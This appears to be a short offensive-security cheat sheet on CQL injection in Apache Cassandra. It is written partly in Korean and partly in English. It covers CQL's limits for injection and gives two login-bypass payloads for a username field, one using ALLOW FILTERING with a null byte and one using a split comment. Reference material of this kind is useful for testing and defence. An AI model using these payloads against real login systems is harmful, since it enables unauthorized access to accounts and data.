# Cassandra Injection

> Apache Cassandra는 무료 오픈 소스 분산형 wide column store 방식의 NoSQL 데이터베이스 관리 시스템입니다.

## Summary

* [CQL Injection Limitations](#cql-injection-limitations)
* [Cassandra Comment](#cassandra-comment)
* [Cassandra Login Bypass](#cassandra-login-bypass)
    * [Example #1](#example-1)
    * [Example #2](#example-2)
* [References](#references)

## CQL Injection Limitations

* Cassandra는 비관계형 데이터베이스이므로 CQL에서는 `JOIN`이나 `UNION` 구문을 지원하지 않습니다. 따라서 여러 테이블에 걸쳐 데이터를 조회하기가 더 어렵습니다.

* 또한 Cassandra에는 데이터베이스 메타데이터를 손쉽게 조회할 수 있는 `DATABASE()`이나 `USER()` 같은 내장 함수가 없습니다.

* Another limitation is the absence of the `OR` operator in CQL, which prevents creating always-true conditions; for instance, a query like `SELECT * FROM table WHERE col1='a' OR col2='b';` will be rejected.

* Time-based SQL injections, which typically rely on functions like `SLEEP()` to introduce a delay, are also difficult to execute in CQL since it doesn’t include a `SLEEP()` function.

* CQL does not allow subqueries or other nested statements, so a query like `SELECT * FROM table WHERE column=(SELECT column FROM table LIMIT 1);` would be rejected.

## Cassandra Comment

```sql
/* Cassandra Comment */
```

## Cassandra Login Bypass

### Example #1

```sql
username: admin' ALLOW FILTERING; %00
password: ANY
```

### Example #2

```sql
username: admin'/*
password: */and pass>'
```

The injection would look like the following SQL query

```sql
SELECT * FROM users WHERE user = 'admin'/*' AND pass = '*/and pass>'' ALLOW FILTERING;
```

## References

* [Cassandra injection vulnerability triggered - DATADOG - January 30, 2023](https://web.archive.org/web/20230130053010/https://docs.datadoghq.com/fr/security/default_rules/appsec-cass-injection-vulnerability-trigger/)
* [Investigating CQL injection in Apache Cassandra - Mehmet Leblebici - December 2, 2022](https://web.archive.org/web/20251213065510/https://www.invicti.com/blog/web-security/investigating-cql-injection-apache-cassandra)
